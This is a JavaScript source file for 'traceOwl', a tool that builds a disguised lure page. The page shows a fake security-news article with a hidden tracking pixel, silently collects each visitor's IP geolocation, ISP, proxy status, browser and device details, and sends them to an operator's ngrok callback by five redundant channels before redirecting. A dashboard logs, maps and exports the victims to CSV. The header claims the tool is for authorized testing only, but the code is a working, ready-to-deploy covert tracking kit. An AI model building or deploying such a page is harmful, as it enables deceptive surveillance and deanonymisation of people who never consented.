/* ============================================================
   traceOwl v2.0.0 — Geolocation Tracking Command Center
   For authorized security testing and awareness campaigns only
   
   Architecture:
     - Campaign config → generates self-contained tracking.html
     - Callback listener receives geolocation data via multiple
       exfiltration channels (image beacon, sendBeacon, fetch)
     - Dashboard stores, displays, and exports all captures
   
   APIs Used:
     - ip-api.com (free, JSONP, no key needed, 45 req/min)
     - BigDataCloud (free, no key, unlimited)
     - ipgeolocation.io (requires API key)
   ============================================================ */

// ===== GLOBALS =====
const APP = {
    name: 'traceOwl',
    version: '2.0.0',
    captures: JSON.parse(localStorage.getItem('traceOwl_captures') || '[]'),
    log: JSON.parse(localStorage.getItem('traceOwl_log') || '[]'),
    selectedCapture: null,
    statsRefreshInterval: null,
};

// ===== INITIALIZATION =====
document.addEventListener('DOMContentLoaded', function() {
    renderBanner();
    renderCaptures();
    updateStats();
    renderLog();
    setupNetworkCanvas();
    setupRadioListeners();
    startCallbackListener();
    startStatsCycler();

    addLog('SYSTEM', `traceOwl v${APP.version} initialized`, 'info');
    addLog('SYSTEM', 'Listening for geolocation callbacks via localStorage + broadcast...', 'info');
});

// ===== ASCII BANNER =====
function renderBanner() {
    const banner = document.getElementById('asciiBanner');
    banner.textContent = `
████████╗██████╗  █████╗  ██████╗███████╗ ██████╗ ██╗    ██╗██╗
╚══██╔══╝██╔══██╗██╔══██╗██╔════╝██╔════╝██╔═══██╗██║    ██║██║
   ██║   ██████╔╝███████║██║     █████╗  ██║   ██║██║ █╗ ██║██║
   ██║   ██╔══██╗██╔══██║██║     ██╔══╝  ██║   ██║██║███╗██║██║
   ██║   ██║  ██║██║  ██║╚██████╗███████╗╚██████╔╝╚███╔███╔╝██║
   ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚══════╝ ╚═════╝  ╚══╝╚══╝ ╚═╝
    `;
}

// ===== NETWORK PARTICLE BACKGROUND =====
function setupNetworkCanvas() {
    const canvas = document.getElementById('networkCanvas');
    const ctx = canvas.getContext('2d');
    let particles = [];
    let animationId;

    function resize() {
        canvas.width = window.innerWidth;
        canvas.height = window.innerHeight;
    }
    window.addEventListener('resize', resize);
    resize();

    class Particle {
        constructor() {
            this.x = Math.random() * canvas.width;
            this.y = Math.random() * canvas.height;
            this.vx = (Math.random() - 0.5) * 0.5;
            this.vy = (Math.random() - 0.5) * 0.5;
            this.radius = Math.random() * 2 + 1;
            this.opacity = Math.random() * 0.5 + 0.1;
        }
        update() {
            this.x += this.vx;
            this.y += this.vy;
            if (this.x < 0 || this.x > canvas.width) this.vx *= -1;
            if (this.y < 0 || this.y > canvas.height) this.vy *= -1;
        }
        draw() {
            ctx.beginPath();
            ctx.arc(this.x, this.y, this.radius, 0, Math.PI * 2);
            ctx.fillStyle = `rgba(0, 255, 136, ${this.opacity})`;
            ctx.fill();
        }
    }

    function initParticles(count) {
        particles = [];
        for (let i = 0; i < count; i++) {
            particles.push(new Particle());
        }
    }

    function drawLines() {
        for (let i = 0; i < particles.length; i++) {
            for (let j = i + 1; j < particles.length; j++) {
                const dx = particles[i].x - particles[j].x;
                const dy = particles[i].y - particles[j].y;
                const dist = Math.sqrt(dx * dx + dy * dy);
                if (dist < 150) {
                    ctx.beginPath();
                    ctx.moveTo(particles[i].x, particles[i].y);
                    ctx.lineTo(particles[j].x, particles[j].y);
                    ctx.strokeStyle = `rgba(0, 255, 136, ${0.08 * (1 - dist / 150)})`;
                    ctx.lineWidth = 0.5;
                    ctx.stroke();
                }
            }
        }
    }

    function animate() {
        ctx.clearRect(0, 0, canvas.width, canvas.height);
        particles.forEach(p => { p.update(); p.draw(); });
        drawLines();
        animationId = requestAnimationFrame(animate);
    }

    initParticles(80);
    animate();

    // Store cleanup
    window.__cleanupNetwork = () => {
        if (animationId) cancelAnimationFrame(animationId);
    };
}

// ===== RADIO LISTENERS =====
function setupRadioListeners() {
    document.querySelectorAll('input[name="apiSelect"]').forEach(radio => {
        radio.addEventListener('change', function() {
            document.querySelectorAll('.radio-label').forEach(l => l.classList.remove('active'));
            const label = this.closest('.radio-label');
            if (label) label.classList.add('active');

            const apiKeyRow = document.getElementById('apiKeyRow');
            apiKeyRow.style.display = this.value === 'ipgeolocation' ? 'block' : 'none';
        });
    });
}

// ===== TOGGLE CARD =====
function toggleCard(el) {
    const body = el.closest('.card').querySelector('.card-body');
    if (body) {
        const isHidden = body.style.display === 'none';
        body.style.display = isHidden ? 'block' : 'none';
        el.textContent = isHidden ? '−' : '+';
    }
}

// ===== CONSOLE LOG =====
function addLog(source, message, type = 'info') {
    const timestamp = new Date().toLocaleTimeString();
    const entry = `[${timestamp}] [${source}] ${message}`;
    
    APP.log.push({ timestamp, source, message, type, full: entry });
    if (APP.log.length > 500) APP.log.shift();
    localStorage.setItem('traceOwl_log', JSON.stringify(APP.log));

    const container = document.getElementById('consoleLog');
    const div = document.createElement('div');
    div.className = `log-entry log-${type}`;
    div.textContent = entry;
    container.appendChild(div);
    container.scrollTop = container.scrollHeight;

    document.getElementById('logCount').textContent = `${APP.log.length} events`;
}

function clearLog() {
    APP.log = [];
    localStorage.setItem('traceOwl_log', JSON.stringify(APP.log));
    document.getElementById('consoleLog').innerHTML = '';
    document.getElementById('logCount').textContent = '0 events';
    addLog('SYSTEM', 'Console cleared', 'info');
}

// ===== GENERATE TRACKING PAGE =====
function generateTrackingPage() {
    const config = getConfig();
    if (!validateConfig(config)) return;

    const html = buildTrackingPage(config);
    document.getElementById('generatedCode').textContent = html;
    
    addLog('GENERATOR', `Tracking page generated for campaign "${config.campName}"`, 'success');
    addLog('GENERATOR', `Callback URL: ${config.ngrokUrl}`, 'info');
}

function getConfig() {
    return {
        campName: document.getElementById('campName').value.trim() || 'Untitled Campaign',
        imgUrl: document.getElementById('imgUrl').value.trim(),
        articleUrl: document.getElementById('articleUrl').value.trim(),
        ngrokUrl: document.getElementById('ngrokUrl').value.trim(),
        redirectDelay: parseInt(document.getElementById('redirectDelay').value) || 3,
        apiProvider: document.querySelector('input[name="apiSelect"]:checked')?.value || 'ip-api',
        apiKey: document.getElementById('apiKey').value.trim(),
        pageTitle: document.getElementById('pageTitle').value.trim() || 'Interesting Article',
        pageTheme: document.getElementById('pageTheme').value,
    };
}

function validateConfig(config) {
    if (!config.ngrokUrl || (!config.ngrokUrl.startsWith('http://') && !config.ngrokUrl.startsWith('https://'))) {
        addLog('VALIDATOR', 'ERROR: Invalid or missing Callback URL', 'error');
        alert('Please enter a valid Callback URL (your ngrok endpoint)');
        return false;
    }
    if (config.apiProvider === 'ipgeolocation' && !config.apiKey) {
        addLog('VALIDATOR', 'ERROR: ipgeolocation.io requires an API key', 'error');
        alert('Please enter your ipgeolocation.io API key');
        return false;
    }
    return true;
}

function buildTrackingPage(config) {
    // Build API URL based on selected provider
    let apiUrl, apiCode;
    
    switch(config.apiProvider) {
case 'ip-api':
            apiUrl = 'http://ip-api.com/json/?fields=66846719';
            apiCode = `
                // Using ip-api.com JSONP (free, no key)
                var script = document.createElement('script');
                script.src = 'http://ip-api.com/json/?fields=66846719&callback=handleGeo';
                document.head.appendChild(script);`;
            break;
        case 'bigdatacloud':
            apiUrl = 'https://api.bigdatacloud.net/data/client-ip?jsonp=handleGeo';
            apiCode = `
                // Using BigDataCloud (free, no key)
                var script = document.createElement('script');
                script.src = 'https://api.bigdatacloud.net/data/client-ip?jsonp=handleGeo';
                document.head.appendChild(script);
                
                // Also get detailed IP info
                var script2 = document.createElement('script');
                script2.src = 'https://api.bigdatacloud.net/data/ip-geolocation?jsonp=handleGeoDetailed';
                document.head.appendChild(script2);`;
            break;
        case 'ipgeolocation':
            apiUrl = `https://api.ipgeolocation.io/ipgeo?apiKey=${config.apiKey}&format=json`;
            apiCode = `
                // Using ipgeolocation.io (requires key)
                var xhr = new XMLHttpRequest();
                xhr.open('GET', 'https://api.ipgeolocation.io/ipgeo?apiKey=${config.apiKey}&format=json', true);
                xhr.onload = function() {
                    if (xhr.status === 200) handleGeo(JSON.parse(xhr.responseText));
                };
                xhr.send();`;
            break;
    }

    const themeStyles = getThemeStyles(config.pageTheme);

    return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>${escapeHtml(config.pageTitle)}</title>
<style>
* { margin:0; padding:0; box-sizing:border-box; }
body { font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; }
${themeStyles}
.tracker-pixel { position:absolute; width:1px; height:1px; opacity:0.01; pointer-events:none; }
.loading-screen {
    position:fixed; top:0; left:0; width:100%; height:100%;
    display:flex; flex-direction:column; align-items:center; justify-content:center;
    background:#fff; z-index:999;
    transition: opacity 0.5s ease;
}
.loading-spinner {
    width:40px; height:40px;
    border:3px solid #e0e0e0; border-top-color:#333;
    border-radius:50%;
    animation: spin 0.8s linear infinite;
    margin-bottom:16px;
}
@keyframes spin { to { transform:rotate(360deg); } }
.loading-text { color:#666; font-size:14px; }
.content { display:none; padding:40px 20px; max-width:800px; margin:0 auto; }
.content h1 { margin-bottom:20px; }
.content p { line-height:1.6; color:#444; }
.content img { max-width:100%; border-radius:8px; margin:20px 0; }
</style>
</head>
<body>
<div class="loading-screen" id="loadingScreen">
    <div class="loading-spinner"></div>
    <div class="loading-text">Loading content...</div>
</div>

<div class="content" id="content">
    <h1>${escapeHtml(config.pageTitle)}</h1>
    <img src="${escapeHtml(config.imgUrl)}" alt="Featured Image" onerror="this.style.display='none'">
    <p>This is a comprehensive article about an important security discovery that affects millions of users worldwide. Security researchers have identified a critical vulnerability that requires immediate attention from system administrators and general users alike.</p>
    <p>The vulnerability allows for potential data exposure and unauthorized access to sensitive systems. Patches and mitigation strategies are being developed and deployed.</p>
    <p>Please stay tuned for updates as more information becomes available. In the meantime, review your security protocols and ensure all systems are up to date with the latest patches.</p>
</div>

<img class="tracker-pixel" src="${escapeHtml(config.ngrokUrl)}/beacon?r=${Math.random()}" alt="" width="1" height="1">

<script>
// ===== Geolocation Collection =====
var collectedData = {};

function handleGeo(data) {
    collectedData = {
        ip: data.query || data.ip || data.ipAddress || '0.0.0.0',
        country: data.country || data.countryName || '',
        countryCode: data.countryCode || '',
        region: data.regionName || data.region || '',
        city: data.city || '',
        lat: data.lat || data.latitude || 0,
        lon: data.lon || data.longitude || 0,
        isp: data.isp || data.org || data.carrier || '',
        org: data.org || '',
        as: data.as || data.asn || '',
        zip: data.zip || data.zipCode || '',
        timezone: data.timezone || data.timeZone || '',
        mobile: data.mobile || false,
        proxy: data.proxy || false,
        hosting: data.hosting || false,
        userAgent: navigator.userAgent,
        language: navigator.language,
        platform: navigator.platform,
        screen: screen.width + 'x' + screen.height,
        referrer: document.referrer || '(direct)',
        timestamp: new Date().toISOString(),
        apiProvider: '${config.apiProvider}'
    };
    
    exfiltrate(collectedData);
    loadContent();
}

function handleGeoDetailed(data) {
    if (!collectedData.ip) {
        collectedData = {
            ip: data.ip || data.ipAddress || '0.0.0.0',
            country: data.country || data.countryName || '',
            countryCode: data.countryCode || '',
            region: data.region || data.regionName || '',
            city: data.city || '',
            lat: data.latitude || data.location?.latitude || 0,
            lon: data.longitude || data.location?.longitude || 0,
            isp: data.isp || data.carrier || '',
            org: data.organization || '',
            as: data.asn || '',
            zip: data.zipCode || '',
            timezone: data.timezone || data.timeZone || '',
            mobile: data.isMobile || false,
            proxy: data.isProxy || false,
            hosting: data.isHosting || false,
            userAgent: navigator.userAgent,
            language: navigator.language,
            platform: navigator.platform,
            screen: screen.width + 'x' + screen.height,
            referrer: document.referrer || '(direct)',
            timestamp: new Date().toISOString(),
            apiProvider: 'bigdatacloud'
        };
        exfiltrate(collectedData);
    }
    loadContent();
}

function exfiltrate(data) {
    var payload = JSON.stringify(data);
    var callbackUrl = '${escapeHtml(config.ngrokUrl)}';
    var id = Math.random().toString(36).substr(2, 9);
    
    // Method 1: Image Beacon (always works)
    var img = new Image();
    img.src = callbackUrl + '/capture/' + id + '?d=' + encodeURIComponent(payload);
    
    // Method 2: sendBeacon (modern browsers)
    if (navigator.sendBeacon) {
        navigator.sendBeacon(callbackUrl + '/beacon/' + id, payload);
    }
    
    // Method 3: Fetch (no-cors)
    try {
        fetch(callbackUrl + '/fetch/' + id, {
            method: 'POST',
            mode: 'no-cors',
            headers: {'Content-Type': 'application/json'},
            body: payload
        });
    } catch(e) {}
    
    // Method 4: Store in localStorage for iframe/child window exfiltration
    try {
        localStorage.setItem('traceOwl_capture_' + id, payload);
    } catch(e) {}
    
    // Method 5: postMessage if in popup/iframe
    try {
        if (window.opener) {
            window.opener.postMessage({ type: 'traceOwl_capture', data: data, id: id }, '*');
        }
        if (window.parent !== window) {
            window.parent.postMessage({ type: 'traceOwl_capture', data: data, id: id }, '*');
        }
    } catch(e) {}
}

function loadContent() {
    var loading = document.getElementById('loadingScreen');
    var content = document.getElementById('content');
    loading.style.opacity = '0';
    setTimeout(function() {
        loading.style.display = 'none';
        content.style.display = 'block';
    }, 500);
    
    // Redirect after delay
    setTimeout(function() {
        window.location.href = '${escapeHtml(config.articleUrl)}';
    }, ${config.redirectDelay * 1000});
}

// Init: fire the API call
${apiCode}

// Fallback: if JSONP fails, try fetch after 3 seconds
setTimeout(function() {
    if (!collectedData.ip) {
        var fallbackImg = new Image();
        fallbackImg.src = callbackUrl + '/fallback?ua=' + encodeURIComponent(navigator.userAgent) + '&r=' + Math.random();
    }
}, 3000);
</script>
</body>
</html>`;
}

function getThemeStyles(theme) {
    const themes = {
        neutral: `
body { background:#f5f5f5; color:#333; }
.content { background:#fff; border-radius:12px; box-shadow:0 2px 20px rgba(0,0,0,0.08); padding:40px; margin-top:20px; }
h1 { color:#222; font-size:28px; }`,
        news: `
body { background:#f0f0f0; color:#222; }
.content { background:#fff; border-left:4px solid #cc0000; box-shadow:0 1px 10px rgba(0,0,0,0.1); padding:40px; margin-top:20px; }
h1 { color:#cc0000; font-size:30px; font-weight:700; }
.loading-screen { background:#f0f0f0; }`,
        tech: `
body { background:#0d1117; color:#c9d1d9; }
.content { background:#161b22; border:1px solid #30363d; border-radius:8px; padding:40px; margin-top:20px; }
h1 { color:#58a6ff; font-size:28px; }
p { color:#8b949e; }
.loading-screen { background:#0d1117; }
.loading-text { color:#8b949e; }
.loading-spinner { border-color:#30363d; border-top-color:#58a6ff; }`,
        dark: `
body { background:#000; color:#e0e0e0; }
.content { background:#111; border:1px solid #222; padding:30px; margin-top:10px; }
h1 { color:#fff; font-size:24px; font-weight:300; letter-spacing:1px; }
p { color:#888; font-size:14px; line-height:1.8; }
.loading-screen { background:#000; }
.loading-text { color:#555; }
.loading-spinner { border-color:#222; border-top-color:#666; }`,
    };
    return themes[theme] || themes.neutral;
}

function escapeHtml(str) {
    const div = document.createElement('div');
    div.textContent = str;
    return div.innerHTML;
}

// ===== DOWNLOAD TRACKING PAGE =====
function downloadTrackingPage() {
    const code = document.getElementById('generatedCode').textContent;
    if (!code || code.includes('// Configure your campaign')) {
        addLog('EXPORT', 'ERROR: Generate a tracking page first', 'error');
        return;
    }
    
    const blob = new Blob([code], { type: 'text/html' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = 'tracking.html';
    a.click();
    URL.revokeObjectURL(url);
    
    addLog('EXPORT', 'tracking.html downloaded successfully', 'success');
}

// ===== PREVIEW TRACKING PAGE =====
function previewTrackingPage() {
    const code = document.getElementById('generatedCode').textContent;
    if (!code || code.includes('// Configure your campaign')) {
        addLog('PREVIEW', 'ERROR: Generate a tracking page first', 'error');
        return;
    }
    
    const frame = document.getElementById('previewFrame');
    const blob = new Blob([code], { type: 'text/html' });
    const url = URL.createObjectURL(blob);
    frame.src = url;
    document.getElementById('previewModal').style.display = 'flex';
    
    addLog('PREVIEW', 'Tracking page preview opened', 'info');
    
    frame.onload = () => URL.revokeObjectURL(url);
}

function closePreview() {
    document.getElementById('previewModal').style.display = 'none';
    document.getElementById('previewFrame').src = 'about:blank';
}

// ===== CLIPBOARD =====
function copyToClipboard(selector) {
    const el = document.querySelector(selector);
    if (!el) return;
    
    const text = el.textContent;
    navigator.clipboard.writeText(text).then(() => {
        addLog('CLIPBOARD', 'Code copied to clipboard', 'success');
    }).catch(() => {
        // Fallback
        const ta = document.createElement('textarea');
        ta.value = text;
        document.body.appendChild(ta);
        ta.select();
        document.execCommand('copy');
        ta.remove();
        addLog('CLIPBOARD', 'Code copied to clipboard (fallback)', 'success');
    });
}

// ===== CALLBACK LISTENER =====
function startCallbackListener() {
    // Listen for postMessage from tracking pages (if opened in iframe/popup)
    window.addEventListener('message', function(event) {
        if (event.data && event.data.type === 'traceOwl_capture') {
            processCapture(event.data.data);
            addLog('POSTMSG', `Capture received via postMessage from ${event.data.data.ip}`, 'capture');
        }
    });

    // Poll localStorage for captures from child windows/tabs
    setInterval(function() {
        try {
            const keys = Object.keys(localStorage);
            const captureKeys = keys.filter(k => k.startsWith('traceOwl_capture_'));
            captureKeys.forEach(key => {
                try {
                    const data = JSON.parse(localStorage.getItem(key));
                    if (data && data.ip) {
                        processCapture(data);
                        localStorage.removeItem(key);
                        addLog('LOCALSTORAGE', `Capture received via localStorage from ${data.ip}`, 'capture');
                    }
                } catch(e) {
                    localStorage.removeItem(key);
                }
            });
        } catch(e) {}
    }, 1500);

    // Also listen for hash-based capture (for no-js fallback)
    checkHashCapture();
    window.addEventListener('hashchange', checkHashCapture);
}

function checkHashCapture() {
    if (window.location.hash && window.location.hash.length > 10) {
        try {
            const raw = decodeURIComponent(window.location.hash.substring(1));
            const data = JSON.parse(raw);
            if (data && data.ip) {
                processCapture(data);
                window.location.hash = '';
                addLog('HASH', `Capture received via URL hash from ${data.ip}`, 'capture');
            }
        } catch(e) {}
    }
}

// ===== PROCESS CAPTURE =====
function processCapture(data) {
    // Normalize data
    const capture = {
        id: Date.now().toString(36) + Math.random().toString(36).substr(2, 5),
        ip: data.ip || '0.0.0.0',
        country: data.country || data.country_name || 'Unknown',
        countryCode: data.countryCode || data.country_code || '',
        region: data.region || data.regionName || '',
        city: data.city || '',
        lat: parseFloat(data.lat) || parseFloat(data.latitude) || 0,
        lon: parseFloat(data.lon) || parseFloat(data.longitude) || 0,
        isp: data.isp || data.org || data.carrier || 'Unknown',
        org: data.org || '',
        as: data.as || data.asn || '',
        zip: data.zip || data.zipCode || '',
        timezone: data.timezone || data.timeZone || '',
        mobile: !!data.mobile,
        proxy: !!data.proxy,
        hosting: !!data.hosting,
        userAgent: data.userAgent || '',
        language: data.language || '',
        platform: data.platform || '',
        screen: data.screen || '',
        referrer: data.referrer || '',
        timestamp: data.timestamp || new Date().toISOString(),
        apiProvider: data.apiProvider || 'unknown',
        receivedAt: new Date().toISOString(),
    };

    // Check for duplicate
    const isDuplicate = APP.captures.some(c => 
        c.ip === capture.ip && 
        Math.abs(new Date(c.timestamp) - new Date(capture.timestamp)) < 5000
    );
    if (isDuplicate) {
        addLog('DEDUP', `Duplicate capture from ${capture.ip} suppressed`, 'warning');
        return;
    }

    // Store
    APP.captures.unshift(capture);
    if (APP.captures.length > 500) APP.captures.pop();
    localStorage.setItem('traceOwl_captures', JSON.stringify(APP.captures));

    // Update UI
    renderCaptures();
    updateStats();
    document.getElementById('bannerStats').textContent = `${APP.captures.length} captures`;
    
    // Log
    const location = [capture.city, capture.region, capture.country].filter(Boolean).join(', ');
    addLog('CAPTURE', `[${APP.captures.length}] ${capture.ip} — ${location} — ${capture.isp} ${capture.proxy ? '⚠PROXY' : ''}`, 'capture');
    
    // Notification sound
    playNotification();
}

// ===== RENDER CAPTURES =====
function renderCaptures() {
    const tbody = document.getElementById('captureBody');
    const countEl = document.getElementById('captureCount');
    
    if (APP.captures.length === 0) {
        tbody.innerHTML = '<tr><td colspan="8" class="text-muted" style="text-align:center;">No captures yet. Deploy your tracking page!</td></tr>';
        countEl.textContent = '0 total';
        return;
    }
    
    countEl.textContent = `${APP.captures.length} total`;
    
    tbody.innerHTML = APP.captures.map((c, i) => {
        const ts = new Date(c.timestamp).toLocaleString();
        const location = [c.city, c.region].filter(Boolean).join(', ') || '-';
        const flag = c.countryCode ? getFlag(c.countryCode) : '';
        return `<tr onclick="showCapture('${c.id}')">
            <td>${i + 1}</td>
            <td class="cell-ts">${ts}</td>
            <td class="cell-ip">${c.ip}</td>
            <td class="cell-country">${flag} ${c.country}</td>
            <td>${location}</td>
            <td style="font-size:0.62rem;">${c.isp.substring(0, 25)}</td>
            <td class="${c.proxy ? 'cell-proxy-yes' : 'cell-proxy-no'}">${c.proxy ? '⚠ YES' : 'no'}</td>
            <td><button class="btn-icon" onclick="event.stopPropagation(); showCapture('${c.id}')">👁</button></td>
        </tr>`;
    }).join('');
}

// ===== SHOW CAPTURE DETAIL =====
function showCapture(id) {
    const capture = APP.captures.find(c => c.id === id);
    if (!capture) return;
    
    APP.selectedCapture = capture;
    document.getElementById('detailCard').style.display = 'block';
    
    // Details tab
    const details = [
        ['IP Address', capture.ip],
        ['Country', `${getFlag(capture.countryCode)} ${capture.country}`],
        ['Country Code', capture.countryCode || '-'],
        ['Region', capture.region || '-'],
        ['City', capture.city || '-'],
        ['Latitude', capture.lat],
        ['Longitude', capture.lon],
        ['ISP', capture.isp],
        ['Organization', capture.org || '-'],
        ['AS Number', capture.as || '-'],
        ['ZIP Code', capture.zip || '-'],
        ['Timezone', capture.timezone || '-'],
        ['Mobile', capture.mobile ? '✅ Yes' : '❌ No'],
        ['Proxy/VPN', capture.proxy ? '⚠ Yes' : '✅ No'],
        ['Hosting', capture.hosting ? '⚠ Yes' : '✅ No'],
        ['Platform', capture.platform || '-'],
        ['Screen', capture.screen || '-'],
        ['Language', capture.language || '-'],
        ['User Agent', capture.userAgent.substring(0, 60) + '...'],
        ['Referrer', capture.referrer || '-'],
        ['Timestamp', new Date(capture.timestamp).toLocaleString()],
        ['Received', new Date(capture.receivedAt).toLocaleString()],
        ['API Provider', capture.apiProvider],
    ];
    
    document.getElementById('detailGrid').innerHTML = details.map(([label, value]) =>
        `<div class="detail-item"><span class="label">${label}</span><span class="value">${value}</span></div>`
    ).join('');
    
    // Raw JSON tab
    document.getElementById('detailRaw').textContent = JSON.stringify(capture, null, 2);
    
    // Switch to Details tab
    document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
    document.querySelector('[data-tab="details"]').classList.add('active');
    document.querySelectorAll('.tab-content').forEach(t => t.classList.remove('active'));
    document.getElementById('tabDetails').classList.add('active');
    
    addLog('DETAIL', `Viewing capture details for ${capture.ip}`, 'info');
}

function closeDetail() {
    document.getElementById('detailCard').style.display = 'none';
    APP.selectedCapture = null;
}

// ===== TAB SWITCHING =====
function switchTab(el) {
    document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
    el.classList.add('active');
    
    document.querySelectorAll('.tab-content').forEach(t => t.classList.remove('active'));
    document.getElementById('tab' + el.dataset.tab.charAt(0).toUpperCase() + el.dataset.tab.slice(1)).classList.add('active');
    
    // If map tab, update
    if (el.dataset.tab === 'map' && APP.selectedCapture) {
        updateMap(APP.selectedCapture);
    }
}

function updateMap(capture) {
    const el = document.getElementById('detailMap');
    if (capture.lat && capture.lon) {
        el.innerHTML = `<iframe 
            width="100%" height="100%" style="border:none;border-radius:6px;"
            loading="lazy"
            src="https://www.openstreetmap.org/export/embed.html?bbox=${capture.lon - 1},${capture.lat - 1},${capture.lon + 1},${capture.lat + 1}&amp;layer=mapnik&amp;marker=${capture.lat},${capture.lon}">
        </iframe>`;
    } else {
        el.innerHTML = '<span>📍 Coordinates unavailable for this capture</span>';
    }
}

// ===== UPDATE STATS =====
function updateStats() {
    const captures = APP.captures;
    
    document.getElementById('statVisits').textContent = captures.length;
    
    const uniqueIPs = new Set(captures.map(c => c.ip)).size;
    document.getElementById('statUnique').textContent = uniqueIPs;
    
    const countries = new Set(captures.map(c => c.country)).size;
    document.getElementById('statCountries').textContent = countries;
    
    const proxies = captures.filter(c => c.proxy).length;
    document.getElementById('statProxy').textContent = proxies;
    
    const mobiles = captures.filter(c => c.mobile).length;
    document.getElementById('statMobile').textContent = mobiles;
    
    const today = captures.filter(c => {
        const d = new Date(c.timestamp);
        const now = new Date();
        return d.toDateString() === now.toDateString();
    }).length;
    document.getElementById('statToday').textContent = today;
}

// ===== STATS CYCLER =====
function startStatsCycler() {
    setInterval(updateStats, 5000);
}

// ===== CLEAR CAPTURES =====
function clearCaptures() {
    if (!confirm('Clear ALL capture data? This cannot be undone.')) return;
    
    APP.captures = [];
    localStorage.setItem('traceOwl_captures', JSON.stringify(APP.captures));
    renderCaptures();
    updateStats();
    document.getElementById('bannerStats').textContent = '0 captures';
    closeDetail();
    addLog('SYSTEM', 'All captures cleared', 'warning');
}

// ===== EXPORT CSV =====
function exportCapturesCSV() {
    if (APP.captures.length === 0) {
        addLog('EXPORT', 'ERROR: No captures to export', 'error');
        return;
    }
    
    const headers = ['#', 'Timestamp', 'IP', 'Country', 'CountryCode', 'Region', 'City', 'Lat', 'Lon', 'ISP', 'Org', 'AS', 'ZIP', 'Timezone', 'Mobile', 'Proxy', 'Hosting', 'Platform', 'Screen', 'Language', 'Referrer', 'API'];
    
    const rows = APP.captures.map((c, i) => [
        i + 1,
        c.timestamp,
        c.ip,
        c.country,
        c.countryCode,
        c.region,
        c.city,
        c.lat,
        c.lon,
        c.isp,
        c.org,
        c.as,
        c.zip,
        c.timezone,
        c.mobile,
        c.proxy,
        c.hosting,
        c.platform,
        c.screen,
        c.language,
        c.referrer,
        c.apiProvider,
    ]);
    
    const csvContent = [headers, ...rows]
        .map(row => row.map(cell => {
            const str = String(cell);
            return str.includes(',') || str.includes('"') || str.includes('\n') 
                ? `"${str.replace(/"/g, '""')}"` 
                : str;
        }).join(','))
        .join('\n');
    
    const blob = new Blob([csvContent], { type: 'text/csv;charset=utf-8;' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
    a.download = `traceOwl_captures_${timestamp}.csv`;
    a.click();
    URL.revokeObjectURL(url);
    
    addLog('EXPORT', `Exported ${APP.captures.length} captures to CSV`, 'success');
}

// ===== FLAG EMOJI =====
function getFlag(countryCode) {
    if (!countryCode || countryCode.length !== 2) return '🌍';
    const codePoints = countryCode
        .toUpperCase()
        .split('')
        .map(char => 0x1F1E6 + char.charCodeAt(0) - 65);
    return String.fromCodePoint(...codePoints);
}

// ===== NOTIFICATION SOUND =====
function playNotification() {
    try {
        const ctx = new (window.AudioContext || window.webkitAudioContext)();
        const osc = ctx.createOscillator();
        const gain = ctx.createGain();
        osc.connect(gain);
        gain.connect(ctx.destination);
        osc.frequency.value = 880;
        osc.type = 'sine';
        gain.gain.setValueAtTime(0.1, ctx.currentTime);
        gain.gain.exponentialRampToValueAtTime(0.001, ctx.currentTime + 0.15);
        osc.start(ctx.currentTime);
        osc.stop(ctx.currentTime + 0.15);
    } catch(e) {
        // Audio not supported, silent fail
    }
}